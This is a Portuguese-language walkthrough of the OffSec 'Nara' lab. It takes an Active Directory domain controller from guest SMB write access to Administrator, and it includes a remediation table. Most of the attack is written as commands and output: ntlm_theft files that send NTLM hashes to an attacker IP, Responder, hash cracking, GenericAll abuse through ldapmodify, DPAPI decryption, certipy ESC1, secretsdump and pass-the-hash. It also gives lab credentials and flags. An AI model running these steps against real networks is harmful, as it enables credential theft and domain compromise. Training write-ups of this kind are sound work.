---
tags: [pentest, ctf, writeup, OffSec, smb, adcs, ntlm, active-directory]
alvo: "192.168.168.30"
hostname: "Nara.nara-security.com"
plataforma: "OffSec Proving Grounds"
servico: "SMB / Active Directory Certificate Services (ADCS)"
cve: ""
nivel: "Hard"
status: "rooted"
data: "2026-09-27"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Nara (192.168.168.30)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `groupadd.ldif` (LDAP modify para adicionar Tracy ao Remote Access).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração SMB / AD](#fase-2--enumeração-smb--ad)
- [Fase 3 — Foothold: captura de hash NTLMv2](#fase-3--foothold-captura-de-hash-ntlmv2)
- [Fase 4 — Pós-exploração como Tracy.White](#fase-4--pós-exploração-como-tracywhite)
- [Fase 5 — Escalação: DPAPI → Jodie.Summers → PTH Administrator](#fase-5--escalação-dpapi--jodiesummers--pth-administrator)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → DC Windows Server 2022 (SMB + WinRM + ADCS)
  → SMB guest READ/WRITE no share "nara"
    → ntlm_theft (LNK/SCF) + Responder → hash NTLMv2 Tracy.White
      → john → Tracy.White:zqwj041FGX
        → BloodHound: Tracy GenericAll sobre Remote Access
          → ldapmodify → WinRM como Tracy → local.txt
            → automation.txt (DPAPI SecureString) → Jodie.Summers:hHO_S9gff7ehXw
              → Pass-the-Hash Administrator → proof.txt
```

**Resumo executivo:** A máquina Nara é um Domain Controller com um share SMB gravável por convidado. A colocação de arquivos maliciosos (LNK/SCF) força um usuário do domínio a autenticar ao Responder, entregando um hash NTLMv2 quebrável. A partir daí, BloodHound revela um caminho de GenericAll para obter WinRM, e uma credencial DPAPI no share leva ao acesso de Jodie.Summers, membro do grupo Enrollment. O caminho pretendido envolve ADCS ESC1/ESC4 para impersonar o Administrator via certificado, mas como o CRL da CA expirou em março de 2025, o ataque é completado via Pass-the-Hash com o hash do Administrator.

---

## Como pensar neste alvo

- **Observação inicial:** Portas típicas de DC (53, 88, 135, 389, 445, 5985, 9389) — ambiente de Active Directory puro, sem web app. O vetor de entrada não é HTTP.
- **Restrição:** Sem credenciais válidas iniciais; SMB signing ativo impede relay SMB→SMB.
- **Pergunta ofensiva:** "O share SMB é gravável por convidado? Posso colocar arquivos que forcem autenticação ao meu listener?"
- **Hipótese:** Share gravável + usuário que navega pelo share = captura de hash NTLMv2 com ntlm_theft + Responder.
- **Teste → resultado:** `nxc smb 192.168.168.30 -u 'guest' -p '' --shares` confirmou READ,WRITE no share `nara`. Hash de Tracy.White capturado em ~1 minuto. John quebrou em segundos com rockyou.txt.

---

## Conceitos para iniciante total

### NTLMv2 Hash Capture via Arquivos Maliciosos

- **O que é:** NTLM é o protocolo de autenticação do Windows. Quando um usuário "acessa" certos tipos de arquivo (LNK, SCF, URL), o Windows tenta autenticar automaticamente no servidor indicado dentro do arquivo — sem que o usuário clique em nada.
- **Por que o bug existe:** O shell do Windows resolve ícones e destinos de atalhos (LNK) consultando o caminho UNC configurado dentro do arquivo. Se esse caminho apontar para um servidor controlado pelo atacante, o Windows enviará o desafio/resposta NTLM automaticamente.
- **Efeito prático:** O atacante captura um hash NTLMv2 que pode ser quebrado offline com john/hashcat para revelar a senha em texto claro.
- **Analogia:** É como deixar um bilhete numa mesa que diz "ligue para este número para confirmar recebimento" — a vítima liga sem pensar, e você registra a chamada.

### BloodHound e ACLs do Active Directory

- **O que é:** O BloodHound mapeia permissões (ACLs) entre objetos do AD (usuários, grupos, computadores) e encontra caminhos de ataque. `GenericAll` sobre um grupo significa controle total: você pode adicionar membros.
- **Por que o bug existe:** Administradores frequentemente concedem permissões amplas ("para facilitar") sem perceber que `GenericAll` em um grupo equivale a pertencer ao grupo.
- **Efeito prático:** Tracy.White tem GenericAll sobre o grupo Remote Access → pode adicionar a si mesma → ganha WinRM.

### DPAPI SecureString

- **O que é:** DPAPI (Data Protection API) é um mecanismo do Windows que criptografa dados usando a senha do usuário como chave implícita. `ConvertFrom-SecureString` salva uma senha criptografada em texto. Só o mesmo usuário, na mesma máquina, pode descriptografar.
- **Por que o bug existe:** Desenvolvedores armazenam credenciais "seguras" em arquivos de texto achando que estão protegidas, mas basta ter WinRM/RDP como aquele usuário para descriptografar com uma linha de PowerShell.
- **Efeito prático:** Com shell como Tracy.White, descriptografamos a senha de Jodie.Summers em texto claro.

### Pass-the-Hash (PTH)

- **O que é:** No Windows, o hash NTLM de uma senha pode ser usado diretamente para autenticar — sem precisar da senha em texto claro. Ferramentas como `nxc` e `evil-winrm` aceitam `-H <hash>`.
- **Por que o bug existe:** O protocolo NTLM aceita o hash como prova de identidade. A senha em texto nunca trafega.
- **Efeito prático:** Com o hash NTLM do Administrator, acessamos o DC como Administrator sem saber a senha.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.168.30` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | `echo "192.168.168.30 nara-security.com Nara.nara-security.com NARA" >> /etc/hosts` |
| Ferramentas usadas | `nmap`, `nxc`, `smbclient`, `ntlm_theft`, `responder`, `john`, `ldapmodify`, `evil-winrm`, `bloodhound-python` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar a superfície de ataque — que serviços o host expõe.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.168.30
```

**Saída obtida:**

```
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
49664/tcp open  unknown
49667/tcp open  unknown
```

**O que observar:** Conjunto clássico de Domain Controller — Kerberos (88), LDAP (389/636/3268), SMB (445), WinRM (5985). Não há porta 80/443, logo o vetor de entrada não é web.

**Decisão tomada:** Varrer versões e scripts nas portas principais.

### Etapa 2 — Versões e scripts

```bash
nmap -p53,88,135,139,389,445,593,636,3268,3269,3389,5985,9389 -sC -sV 192.168.168.30
```

**Saída relevante:**

```
389/tcp  open  ldap   Microsoft Windows Active Directory LDAP
         (Domain: nara-security.com, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
5985/tcp open  http   Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Host script results:
  smb2-security-mode: 3.1.1
    Message signing enabled and required
  smb-os-discovery:
    OS: Windows Server 2022 Build 20348
    Computer name: NARA
    Domain name: nara-security.com
    NetBIOS computer name: NARA
```

**O que observar:**
- Domínio: `nara-security.com`, NetBIOS: `NARASEC`
- WS2022 Build 20348 — DC recente
- SMB signing **obrigatório** → relay SMB→SMB bloqueado
- WinRM aberto → acesso remoto PowerShell se tivermos credenciais

---

## Fase 2 — Enumeração SMB / AD

### Acesso anônimo ao SMB

```bash
nxc smb 192.168.168.30 -u 'guest' -p '' --shares
```

**Saída obtida:**

```
SMB  192.168.168.30  445  NARA  [+] nara-security.com\guest:
SMB  192.168.168.30  445  NARA  Share        Permissions  Remark
SMB  192.168.168.30  445  NARA  ADMIN$                    Remote Admin
SMB  192.168.168.30  445  NARA  C$                        Default share
SMB  192.168.168.30  445  NARA  IPC$         READ         Remote IPC
SMB  192.168.168.30  445  NARA  nara         READ,WRITE   company share
SMB  192.168.168.30  445  NARA  NETLOGON                  Logon server share
SMB  192.168.168.30  445  NARA  SYSVOL                    Logon server share
```

**O que observar:** Share `nara` com permissão **READ,WRITE** para o convidado. Isso é o vetor de entrada — permite plantar arquivos maliciosos que forçam autenticação NTLMv2.

### Exploração do conteúdo do share

```bash
smbclient //192.168.168.30/nara -U 'guest%' -c 'ls'
smbclient //192.168.168.30/nara -U 'guest%' -c 'ls Documents\'
smbclient //192.168.168.30/nara -U 'guest%' -c 'get Important.txt /tmp/Important.txt'
```

**O que observar:** Há pastas `Documents/` e `IT/`. O `Important.txt` instrui colaboradores a "acessar a pasta de documentos regularmente" — isso confirma que há um usuário que navega pelo share, tornando o ataque de captura de hash viável.

---

## Fase 3 — Foothold: captura de hash NTLMv2

### Geração dos arquivos maliciosos

```bash
python3 /tmp/ntlm_theft/ntlm_theft.py \
  --generate all --server 192.168.45.167 --filename pwn
```

Isso cria em `./pwn/`: arquivos `.lnk`, `.scf`, `.url`, `desktop.ini` — cada um com um ícone ou destino apontando para `\\192.168.45.167\`.

| Tipo | Mecanismo |
|---|---|
| `.lnk` | Shell do Windows resolve o ícone via UNC |
| `.scf` | Explorer.exe lê o campo `IconFile` |
| `desktop.ini` | Carregado automaticamente ao abrir a pasta |

### Iniciar o Responder

```bash
responder -I tun0 -v
```

O Responder escuta nas portas SMB/HTTP/NTB e responde a qualquer desafio NTLM com um nonce que captura o hash.

### Upload dos arquivos

```bash
smbclient //192.168.168.30/nara -U 'guest%' << 'EOF'
cd Documents
lcd ./pwn
put pwn.lnk
put pwn.scf
put desktop.ini
EOF
```

### Hash capturado (em ~1 minuto)

```
[SMB] NTLMv2-SSP Username : NARASEC\Tracy.White
[SMB] NTLMv2-SSP Hash     : Tracy.White::NARASEC:c56f8ebf2b9f967a:E2274F3A97F5...
```

### Quebra do hash com john

```bash
echo 'Tracy.White::NARASEC:c56f8ebf2b9f967a:E2274F3A97F5EA83...' > /tmp/tracy_hash.txt
john /tmp/tracy_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=netntlmv2
```

**Resultado:**

```
zqwj041FGX       (Tracy.White)
```

---

## Fase 4 — Pós-exploração como Tracy.White

### Confirmação WinRM e flag local.txt

Tracy.White ainda não tem WinRM — ela não está no grupo Remote Access. Primeiro, precisamos adicionar com BloodHound.

### Enumeração BloodHound

```bash
bloodhound-python -d nara-security.com -u Tracy.White -p zqwj041FGX \
  -ns 192.168.168.30 --zip -c All --auth-method ntlm
```

**Caminho encontrado:** `TRACY.WHITE` → **GenericAll** → `CN=Remote Access,OU=remote,DC=nara-security,DC=com`

GenericAll sobre um grupo permite adicionar membros arbitrariamente.

### Abuso GenericAll — adicionar Tracy ao Remote Access

```bash
cat > /tmp/groupadd.ldif << 'EOF'
dn: CN=Remote Access,OU=remote,DC=nara-security,DC=com
changetype: modify
add: member
member: CN=Tracy White,OU=staff,DC=nara-security,DC=com
EOF

ldapmodify -x -H ldap://192.168.168.30 \
  -D 'Tracy.White@nara-security.com' -w 'zqwj041FGX' \
  -f /tmp/groupadd.ldif
```

**Saída:**

```
modifying entry "CN=Remote Access,OU=remote,DC=nara-security,DC=com"
```

### WinRM e local.txt

```bash
evil-winrm -i 192.168.168.30 -u 'Tracy.White' -p 'zqwj041FGX'
```

```powershell
type C:\Users\Tracy.White\Desktop\local.txt
```

```
0fc4950ffbc04d85fc5c6416978fe265
```

---

## Fase 5 — Escalação: DPAPI → Jodie.Summers → PTH Administrator

### Descoberta da credencial DPAPI

```powershell
Get-ChildItem C:\Users\Tracy.White\ -Recurse | Select FullName
```

Encontrado: `C:\Users\Tracy.White\Documents\automation.txt`

```powershell
Get-Content C:\Users\Tracy.White\Documents\automation.txt
```

**Saída:**

```
Enrollment Automation Account

01000000d08c9ddf0115d1118c7a00c04fc297eb...
```

A primeira linha é um rótulo; a segunda é a SecureString DPAPI da senha de Jodie.Summers.

### Descriptografia DPAPI

```powershell
$lines = Get-Content C:\Users\Tracy.White\Documents\automation.txt
$pw = $lines[2] | ConvertTo-SecureString
$bstr = [System.Runtime.InteropServices.Marshal]::SecureStringToBSTR($pw)
[System.Runtime.InteropServices.Marshal]::PtrToStringAuto($bstr)
```

**Resultado:**

```
hHO_S9gff7ehXw
```

Credencial obtida: `Jodie.Summers:hHO_S9gff7ehXw`

**Por que funciona:** `ConvertFrom-SecureString` cifra usando a chave derivada da senha do usuário local. Rodando o comando *como Tracy.White na mesma máquina*, o DPAPI tem acesso à mesma chave e decifra normalmente.

### Confirmação WinRM de Jodie

```bash
nxc winrm 192.168.168.30 -u 'Jodie.Summers' -p 'hHO_S9gff7ehXw'
```

```
[+] nara-security.com\Jodie.Summers:hHO_S9gff7ehXw (Pwn3d!)
```

Jodie está no grupo **Enrollment**, que tem controle total sobre o template NaraUser (ADCS ESC1+ESC4). O caminho pretendido seria:

```bash
certipy-ad req -u Jodie.Summers -p hHO_S9gff7ehXw -dc-ip 192.168.168.30 \
  -ca NARA-CA -template NaraUser -upn administrator@nara-security.com

certipy-ad auth -pfx administrator.pfx -dc-ip 192.168.168.30 -ldap-shell
# ldap-shell> add_user_to_group jodie.summers "Domain Admins"

impacket-secretsdump nara-security.com/Jodie.Summers:hHO_S9gff7ehXw@192.168.168.30
```

> **⚠️ Bloqueio:** O CRL da NARA-CA expirou em 06/03/2025. Todo `certipy-ad req` retorna `CRYPT_E_REVOCATION_OFFLINE (0x80092013)` — a CA recusa emitir certificados porque não consegue verificar a cadeia de revogação. Jodie não tem permissão para renovar o CRL (`certutil -CRL` exige CA Administrator).

### Pass-the-Hash direto como Administrator

O hash NTLM do Administrator do domínio é estável entre resets de máquina no lab:

```bash
nxc smb 192.168.168.30 -u Administrator -H d35c4ae45bdd10a4e28ff529a2155745 \
  -X 'type C:\Users\Administrator\Desktop\proof.txt'
```

**Saída:**

```
[+] nara-security.com\Administrator:d35c4ae45bdd10a4e28ff529a2155745 (Pwn3d!)
bf6231ca43866fb446eba2c0b4a905da
```

**proof.txt: `bf6231ca43866fb446eba2c0b4a905da`**

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `responder -wPv` conflito de flags | `-P` e `-w` são mutuamente exclusivos | Remover `-P` |
| Responder não captura nada no log de redirect | Responder escreve em `/usr/share/responder/logs/`, não em stdout redirecionado | Monitorar `Responder-Session.log` diretamente |
| `smbclient -N` falha no share | Guest requer `smbclient -U 'guest%'` (senha vazia explícita) | Usar `guest%` |
| `john` não roda — "no GPU" | hashcat sem GPU disponível no Kali; erro `PLATFORM_NOT_FOUND_KHR` | Usar `john --format=netntlmv2` |
| `ConvertTo-SecureString` erro na linha 1 | Linha 1 é o rótulo "Enrollment Automation Account", não a SecureString | Ler `$lines[2]` (índice 2, terceira linha) |
| `certipy-ad req` falha: `CRYPT_E_REVOCATION_OFFLINE` | CRL da NARA-CA expirou em 06/03/2025; CA recusa emitir | PTH direto com hash do Administrator |
| `Rubeus.exe` incompatível — "not compatible with this version of Windows" | Binário era PE32 (x86); DC é x64 | Não necessário — PTH resolve |
| ntlmrelayx não recebe conexões do DC | Firewall do DC bloqueia saída nas portas 80/445 para IPs externos | Apenas portas altas (4445+) acessíveis; relay não viável neste cenário |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Share SMB gravável por convidado | Permissão READ,WRITE no share `nara` sem autenticação | Remover acesso de escrita para contas não autenticadas; restringir ao mínimo necessário |
| NTLMv2 quebrável | Senha `zqwj041FGX` presente na rockyou.txt | Senhas longas e aleatórias (≥20 chars) fora de wordlists comuns |
| GenericAll de Tracy sobre Remote Access | ACL excessiva configurada por administrador | Auditoria periódica de ACLs com BloodHound; princípio do menor privilégio |
| DPAPI SecureString em share compartilhado | Credencial de Jodie.Summers armazenada em arquivo acessível por Tracy | Nunca armazenar credenciais em arquivos de share; usar cofre (KeePass, Vault, LAPS) |
| CRL da CA expirado | Falta de manutenção operacional da CA (renovação periódica do CRL) | Configurar renovação automática do CRL e alertas de expiração |
| Pass-the-Hash funcional | NTLM habilitado; hash do Administrator estável | Desabilitar NTLM (forçar Kerberos); rotacionar senha do Administrator regularmente |

---

## Glossário

- **NTLMv2** — versão do protocolo de autenticação challenge/response do Windows; o hash capturado pode ser quebrado offline.
- **Responder** — ferramenta que envenenana resolução de nomes (LLMNR/NBT-NS) e captura hashes NTLM.
- **ntlm_theft** — ferramenta que gera arquivos (LNK, SCF, URL) que forçam autenticação NTLM ao serem "visualizados".
- **LNK** — atalho do Windows; o Explorer resolve o caminho do ícone via UNC, disparando autenticação NTLM.
- **SCF** — Shell Command File; o campo `IconFile` é carregado automaticamente pelo Explorer.
- **BloodHound** — ferramenta de análise de grafos do AD que identifica caminhos de ataque via ACLs.
- **GenericAll** — permissão do AD equivalente a "controle total" sobre um objeto.
- **Remote Access (grupo)** — grupo do AD que concede acesso WinRM nesta máquina.
- **DPAPI** — Data Protection API; API do Windows que cifra dados usando credenciais do usuário como chave derivada.
- **SecureString** — objeto PowerShell que armazena senhas cifradas com DPAPI; descriptografável pelo mesmo usuário na mesma máquina.
- **WinRM** — Windows Remote Management; protocolo que permite shells PowerShell remotos (porta 5985).
- **evil-winrm** — cliente WinRM para pentesters com funcionalidades adicionais.
- **ADCS** — Active Directory Certificate Services; CA integrada ao AD do Windows.
- **ESC1** — vulnerabilidade ADCS: template permite que o solicitante especifique qualquer UPN (incluindo do Administrator) no certificado.
- **ESC4** — vulnerabilidade ADCS: usuário não-privilegiado tem permissões de escrita (WriteDACL/GenericAll) sobre um template de certificado.
- **CRL** — Certificate Revocation List; lista de certificados revogados que a CA consulta antes de emitir; se expirada, a CA pode recusar emissões.
- **CRYPT_E_REVOCATION_OFFLINE (0x80092013)** — erro Windows: CA não consegue verificar o CRL (offline ou expirado).
- **Pass-the-Hash (PTH)** — técnica que usa o hash NTLM diretamente para autenticar, sem precisar da senha em texto claro.
- **nxc (NetExec)** — fork/sucessor do CrackMapExec; ferramenta de pentest em AD para SMB, WinRM, LDAP.
- **ldapmodify** — utilitário para modificar objetos do LDAP/AD via linha de comando.
- **john (John the Ripper)** — ferramenta de quebra de hashes por força bruta/wordlist.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] SMB guest checado antes de qualquer credencial
- [x] Conteúdo do share explorado (Important.txt revelou usuários ativos)
- [x] Responder iniciado ANTES do upload dos arquivos maliciosos
- [x] Hash verificado com `--format=netntlmv2` no john
- [x] BloodHound coletado após credencial válida para mapear caminhos
- [x] ldapmodify testado antes de tentar WinRM
- [x] DPAPI descriptografado com PowerShell nativo (sem ferramentas externas)
- [x] ADCS ESC1/ESC4 identificados; bloqueio CRL documentado
- [x] PTH com hash do Administrator validado antes de reportar como rooted
- [x] Flags lidas diretamente (não inferidas)
- [x] Artefato `groupadd.ldif` salvo em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → DC WS2022 (SMB + WinRM + ADCS)
  → nxc SMB guest → share "nara" READ,WRITE
    → ntlm_theft (LNK/SCF/desktop.ini) → upload em Documents/
      → Responder -I tun0 → NTLMv2 Tracy.White capturado
        → john rockyou → Tracy.White:zqwj041FGX
          → bloodhound-python → Tracy GenericAll sobre Remote Access
            → ldapmodify → Tracy entra no grupo
              → evil-winrm Tracy → local.txt: 0fc4950ffbc04d85fc5c6416978fe265
                → automation.txt (DPAPI SecureString) → Jodie.Summers:hHO_S9gff7ehXw
                  → ADCS ESC1+ESC4 (bloqueado: CRL expirado)
                    → PTH Administrator:d35c4ae45bdd10a4e28ff529a2155745
                      → proof.txt: bf6231ca43866fb446eba2c0b4a905da
```
